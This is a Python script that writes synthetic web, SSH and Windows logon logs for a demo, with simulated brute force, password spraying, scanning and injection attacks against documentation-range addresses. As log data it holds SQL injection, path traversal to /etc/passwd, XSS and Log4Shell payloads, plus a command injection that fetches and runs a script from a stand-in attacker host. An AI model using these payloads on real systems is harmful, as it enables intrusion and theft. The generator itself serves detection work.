"""Generates realistic demo logs: a day of normal traffic plus simulated attacks.

All addresses come from the RFC 5737 documentation ranges (192.0.2.0/24,
198.51.100.0/24, 203.0.113.0/24), so the demo never points at a real host.
Legit users live in 198.51.100.0/24; attackers in the other two.
"""

from __future__ import annotations

import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

BASE = datetime(2026, 12, 10, 0, 0, 0, tzinfo=timezone.utc)
HOST = "web01"

BROWSERS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
]
PAGES = ["/", "/products", "/products/42", "/products/17", "/cart", "/login", "/about",
         "/blog/securing-ssh", "/static/app.js", "/static/style.css", "/api/v1/items?page=2",
         "/search?q=wireless+headphones", "/contact"]


class _Gen:
    def __init__(self, seed: int):
        self.rnd = random.Random(seed)
        self.web: list[tuple[datetime, str]] = []
        self.ssh: list[tuple[datetime, str]] = []
        self.win: list[tuple[datetime, str]] = []

    # ---------------------------------------------------------- formatters
    def access(self, t, ip, method, path, status, ua, size=None):
        size = size if size is not None else self.rnd.randint(200, 48000)
        self.web.append((t, f'{ip} - - [{t:%d/%b/%Y:%H:%M:%S %z}] "{method} {path} HTTP/1.1" '
                            f'{status} {size} "-" "{ua}"'))

    def sshd(self, t, msg):
        pid = self.rnd.randint(1000, 65000)
        self.ssh.append((t, f"{t.isoformat(timespec='microseconds')} {HOST} sshd[{pid}]: {msg}"))

    def port(self):
        return self.rnd.randint(32768, 60999)

    def winevent(self, t, event_id, user, ip, logon_type):
        self.win.append((t, json.dumps({
            "TimeCreated": t.isoformat(timespec="milliseconds"), "Id": event_id,
            "TargetUserName": user, "IpAddress": ip, "LogonType": logon_type,
        })))

    # ------------------------------------------------------------- traffic
    def normal_traffic(self):
        users = [f"198.51.100.{i}" for i in range(2, 60)]
        for _ in range(4000):
            t = BASE + timedelta(seconds=self.rnd.gauss(13 * 3600, 4 * 3600) % 86400)
            path = self.rnd.choice(PAGES)
            status = self.rnd.choices([200, 304, 404, 302], [85, 8, 4, 3])[0]
            self.access(t, self.rnd.choice(users), "GET", path, status, self.rnd.choice(BROWSERS))
        for hour in (8, 12, 17, 22):  # admins logging in by key
            t = BASE + timedelta(hours=hour, minutes=self.rnd.randint(0, 59))
            self.sshd(t, f"Accepted publickey for deploy from 198.51.100.10 port {self.port()} ssh2: "
                         "ED25519 SHA256:q8Fz0rXbJmW1lYc1Zs5mX0e2wGd7yTkL3pR9oVhNaU4")
        t = BASE + timedelta(hours=9, minutes=3)  # a human typo is not an attack
        self.sshd(t, f"Failed password for alice from 198.51.100.23 port {self.port()} ssh2")
        self.sshd(t + timedelta(seconds=7), f"Accepted password for alice from 198.51.100.23 port {self.port()} ssh2")

    def ssh_brute_force_success(self):
        ip, t = "203.0.113.45", BASE + timedelta(hours=3, minutes=12)
        for _ in range(64):
            t += timedelta(seconds=self.rnd.uniform(2, 6))
            self.sshd(t, f"Failed password for root from {ip} port {self.port()} ssh2")
        t += timedelta(seconds=4)
        self.sshd(t, f"Accepted password for root from {ip} port {self.port()} ssh2")

    def ssh_password_spraying(self):
        ip, t = "192.0.2.77", BASE + timedelta(hours=5, minutes=40)
        for user in ["admin", "test", "oracle", "ubuntu", "postgres", "git", "pi", "ftpuser",
                     "support", "guest", "jenkins", "user"]:
            t += timedelta(seconds=self.rnd.uniform(5, 15))
            self.sshd(t, f"Invalid user {user} from {ip} port {self.port()}")
            self.sshd(t + timedelta(seconds=1),
                      f"Failed password for invalid user {user} from {ip} port {self.port()} ssh2")

    def sqlmap_scan(self):
        ip, t = "203.0.113.10", BASE + timedelta(hours=9, minutes=27)
        ua = "sqlmap/1.8.11#stable (https://sqlmap.org)"
        payloads = [
            "1' AND '1'='1", "1' OR '1'='1' -- ", "1 UNION ALL SELECT NULL,NULL,NULL--",
            "1 AND SLEEP(5)", "1' AND (SELECT 1 FROM information_schema.tables)--",
            "1%27%20UNION%20SELECT%20username,password%20FROM%20users--",
            "1;WAITFOR DELAY '0:0:5'--", "1) AND 7413=BENCHMARK(5000000,MD5(1))",
        ]
        for i in range(48):
            t += timedelta(seconds=self.rnd.uniform(0.5, 3))
            p = self.rnd.choice(payloads).replace(" ", "%20")
            status = 200 if i == 30 else self.rnd.choice([500, 403, 400])
            self.access(t, ip, "GET", f"/products?id={p}", status, ua)

    def directory_bruteforce(self):
        ip, t = "192.0.2.150", BASE + timedelta(hours=11, minutes=30)
        ua = "gobuster/3.6"
        words = ["admin", "backup", "old", "test", "dev", "api", "private", "uploads", "tmp", "db",
                 "console", "manager", "panel", "cgi-bin", "staging", "files", "logs", "secret"]
        for i in range(220):
            t += timedelta(seconds=self.rnd.uniform(0.2, 1.2))
            self.access(t, ip, "GET", f"/{self.rnd.choice(words)}{i % 37 or ''}", 404, ua, size=162)
        for path, status in [("/.env", 404), ("/.git/config", 200), ("/wp-config.php", 404),
                             ("/backup.sql", 404), ("/phpmyadmin/", 404), ("/server-status", 403)]:
            t += timedelta(seconds=1)
            self.access(t, ip, "GET", path, status, ua)

    def lfi_and_rce(self):
        ip, t = "203.0.113.88", BASE + timedelta(hours=14, minutes=20)
        ua = self.rnd.choice(BROWSERS)
        attempts = [
            ("/download?file=../../../../etc/passwd", 200),
            ("/download?file=..%2F..%2F..%2Fetc%2Fshadow", 403),
            ("/download?file=%252e%252e%252f%252e%252e%252fetc%252fpasswd", 404),
            ("/download?file=php://filter/convert.base64-encode/resource=index.php", 404),
            ("/ping?host=127.0.0.1;cat%20/etc/passwd", 500),
            ("/ping?host=127.0.0.1|whoami", 500),
            ("/ping?host=$(curl%20http://203.0.113.88/x.sh|sh)", 500),
        ]
        for path, status in attempts:
            t += timedelta(seconds=self.rnd.uniform(5, 20))
            self.access(t, ip, "GET", path, status, ua)

    def xss_and_log4shell(self):
        ip, t = "203.0.113.99", BASE + timedelta(hours=16, minutes=5)
        for path in ["/search?q=<script>alert(document.cookie)</script>",
                     "/search?q=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E",
                     "/contact?name=<svg/onload=alert(1)>"]:
            t += timedelta(seconds=9)
            self.access(t, ip, "GET", path, 200, self.rnd.choice(BROWSERS))
        t += timedelta(seconds=30)
        self.access(t, ip, "GET", "/", 200, "${jndi:ldap://203.0.113.99:1389/Exploit}")

    def http_flood(self):
        ip, t = "192.0.2.200", BASE + timedelta(hours=19, minutes=2)
        for _ in range(650):
            t += timedelta(milliseconds=self.rnd.randint(40, 120))
            self.access(t, ip, "GET", "/search?q=" + str(self.rnd.randint(0, 99999)),
                        self.rnd.choice([200, 200, 503]), "python-requests/2.32.3")

    def windows_activity(self):
        # Normal: employees on RDP and file shares, plus a typo.
        for hour, user, ip, lt in [(8, "ana", "198.51.100.15", 10), (9, "luis", "198.51.100.20", 3),
                                   (13, "ana", "198.51.100.15", 10), (16, "marta", "198.51.100.21", 3)]:
            t = BASE + timedelta(hours=hour, minutes=self.rnd.randint(0, 59))
            self.winevent(t, 4624, user, ip, lt)
        t = BASE + timedelta(hours=10, minutes=5)
        self.winevent(t, 4625, "marta", "198.51.100.21", 3)
        self.winevent(t + timedelta(seconds=6), 4624, "marta", "198.51.100.21", 3)

        # Attack 1: RDP brute force against the local administrator, which succeeds.
        ip, t = "203.0.113.60", BASE + timedelta(hours=1, minutes=47)
        for _ in range(40):
            t += timedelta(seconds=self.rnd.uniform(1, 4))
            self.winevent(t, 4625, "Administrador", ip, 10)
        self.winevent(t + timedelta(seconds=3), 4624, "Administrador", ip, 10)

        # Attack 2: SMB password spraying across many accounts.
        ip, t = "192.0.2.90", BASE + timedelta(hours=21, minutes=10)
        for user in ["admin", "backup", "scanner", "svc_sql", "contabilidad", "rrhh", "it",
                     "invitado", "soporte", "dev"]:
            t += timedelta(seconds=self.rnd.uniform(3, 8))
            self.winevent(t, 4625, user, ip, 3)

    def build(self):
        self.normal_traffic()
        self.ssh_brute_force_success()
        self.ssh_password_spraying()
        self.sqlmap_scan()
        self.directory_bruteforce()
        self.lfi_and_rce()
        self.xss_and_log4shell()
        self.http_flood()
        self.windows_activity()
        return sorted(self.web), sorted(self.ssh), sorted(self.win)


def write_samples(outdir: Path, seed: int = 42) -> list[Path]:
    outdir.mkdir(parents=True, exist_ok=True)
    web, ssh, win = _Gen(seed).build()
    files = {"access.log": web, "auth.log": ssh, "security.jsonl": win}
    paths = []
    for name, lines in files.items():
        path = outdir / name
        path.write_text("\n".join(line for _, line in lines) + "\n", encoding="utf-8")
        paths.append(path)
    return paths
